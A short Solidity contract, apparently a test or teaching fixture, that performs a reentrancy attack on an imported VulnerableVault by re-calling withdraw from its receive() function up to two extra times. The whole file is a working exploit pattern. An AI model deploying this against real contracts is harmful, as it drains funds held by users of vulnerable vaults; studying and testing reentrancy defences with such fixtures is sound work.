
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./VulnerableVault.sol";

contract ReentrantAttacker {
    VulnerableVault public vault;
    uint256 public reentries;

    constructor(address _vault) {
        vault = VulnerableVault(_vault);
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (reentries < 2 && address(vault).balance >= 1 ether) {
            reentries++;
            vault.withdraw();
        }
    }
}
